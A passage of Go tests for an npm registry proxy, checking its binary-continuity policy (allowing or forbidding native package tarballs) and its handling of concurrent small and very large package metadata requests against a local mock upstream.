					"1.3.3":                 packEntry(rollPkg, "1.3.3", "/@rolldown/binding-linux-x64-gnu/-/binding-linux-x64-gnu-1.3.3.tgz"),
					"1.3.4":                 packEntry(rollPkg, "1.3.4", "/@rolldown/binding-linux-x64-gnu/-/binding-linux-x64-gnu-1.3.4.tgz"),
				},
			})
		default:
			w.WriteHeader(http.StatusNotFound)
		}
	}))
	defer upstream.Close()

	st, err := store.New(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	opts, err := policy.OptionsForProfile(policy.ProfileBalanced)
	if err != nil {
		t.Fatal(err)
	}
	srv, err := NewServer(Config{
		UpstreamURL:          upstream.URL,
		Store:                st,
		Engine:               policy.NewEngine(opts),
		AllowPrivateUpstream: true,
	})
	if err != nil {
		t.Fatal(err)
	}
	get := func(p string) *httptest.ResponseRecorder {
		req := httptest.NewRequest(http.MethodGet, "http://127.0.0.1:4873"+p, nil)
		rec := httptest.NewRecorder()
		srv.ServeHTTP(rec, req)
		return rec
	}

	if r := get("/@img/sharp-linux-x64/-/sharp-linux-x64-0.35.6.tgz"); r.Code != http.StatusOK {
		t.Fatalf("sharp semver binary continuity = %d, want 200 (body=%s)", r.Code, r.Body.String())
	}
	if r := get("/@img/sharp-linux-x64/-/sharp-linux-x64-0.35.7.tgz"); r.Code != http.StatusForbidden {
		t.Fatalf("sharp added extra binary = %d, want 403", r.Code)
	}
	if r := get("/@rolldown/binding-linux-x64-gnu/-/binding-linux-x64-gnu-1.3.4.tgz"); r.Code != http.StatusOK {
		t.Fatalf("rolldown ancient canary continuity = %d, want 200 (body=%s)", r.Code, r.Body.String())
	}
}

func TestConcurrentSmallPackumentsAndMegaPackumentEscalation(t *testing.T) {
	var inFlight atomic.Int32
	var maxInFlight atomic.Int32

	bigReadme := strings.Repeat("A", 3<<20) // 3 MiB -> exceeds 2 MiB small rawCap, triggers deadlock-free spill escalation
	var upstream *httptest.Server
	upstream = httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		cur := inFlight.Add(1)
		for {
			prev := maxInFlight.Load()
			if cur <= prev || maxInFlight.CompareAndSwap(prev, cur) {
				break
			}
		}
		defer inFlight.Add(-1)

		pkg := strings.TrimPrefix(r.URL.Path, "/")
		time.Sleep(60 * time.Millisecond)
		w.Header().Set("Content-Type", "application/json")
		if pkg == "mega-pkg" {
			fmt.Fprintf(w, `{"name":"mega-pkg","readme":"%s","dist-tags":{"latest":"1.0.0"},"versions":{"1.0.0":{"name":"mega-pkg","version":"1.0.0","dist":{"tarball":"%s/mega-pkg/-/mega-pkg-1.0.0.tgz"}}}}`, bigReadme, upstream.URL)
			return
		}
		fmt.Fprintf(w, `{"name":"%s","dist-tags":{"latest":"1.0.0"},"versions":{"1.0.0":{"name":"%s","version":"1.0.0","dist":{"tarball":"%s/%s/-/%s-1.0.0.tgz"}}}}`, pkg, pkg, upstream.URL, pkg, pkg)
	}))
	defer upstream.Close()

	st, err := store.New(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	srv, err := NewServer(Config{
		UpstreamURL:          upstream.URL,
		Store:                st,
		MaxInFlightBytes:     320 << 20, // 64 MiB metadataBudget -> 16 concurrent 4 MiB small packument slots
		MaxPackumentBytes:    64 << 20,
		AllowPrivateUpstream: true,
	})
	if err != nil {
		t.Fatal(err)
	}

	// Fire 12 small packuments + 2 mega-packuments simultaneously:
	// - Small packuments must run concurrently (maxInFlight >= 4, NOT serialized at 1!)
	// - Mega-packuments must escalate cleanly without deadlock and return 200 with rewritten tarball URL.
	var wg sync.WaitGroup
	errs := make(chan error, 16)
	start := time.Now()
	for i := range 12 {
		wg.Add(1)
		go func(idx int) {
			defer wg.Done()
			name := fmt.Sprintf("small-pkg-%d", idx)
			req := httptest.NewRequest(http.MethodGet, "http://127.0.0.1:4873/"+name, nil)
			rec := httptest.NewRecorder()
			srv.ServeHTTP(rec, req)
			if rec.Code != http.StatusOK {
				errs <- fmt.Errorf("%s: status=%d body=%s", name, rec.Code, rec.Body.String())
			}
		}(i)
	}
	for i := range 2 {
		wg.Add(1)
		go func(idx int) {
			defer wg.Done()
			req := httptest.NewRequest(http.MethodGet, "http://127.0.0.1:4873/mega-pkg?run="+fmt.Sprint(idx), nil)
			rec := httptest.NewRecorder()
			srv.ServeHTTP(rec, req)
			if rec.Code != http.StatusOK {
				errs <- fmt.Errorf("mega-pkg[%d]: status=%d body=%s", idx, rec.Code, rec.Body.String())
				return
			}
			if !strings.Contains(rec.Body.String(), "http://127.0.0.1:4873/mega-pkg/-/mega-pkg-1.0.0.tgz") {
				errs <- fmt.Errorf("mega-pkg[%d]: tarball URL not rewritten", idx)
			}
		}(i)
	}
	wg.Wait()
	close(errs)
	elapsed := time.Since(start)
	for err := range errs {
		t.Fatal(err)
	}
	if peak := maxInFlight.Load(); peak < 4 {
		t.Fatalf("expected concurrent packument execution (peak >= 4), got peak=%d (elapsed=%v)", peak, elapsed)
	}
	if inUse := srv.metadataBudget.InUse(); inUse != 0 {
		t.Fatalf("metadataBudget leaked bytes after completion: InUse=%d", inUse)
	}
}
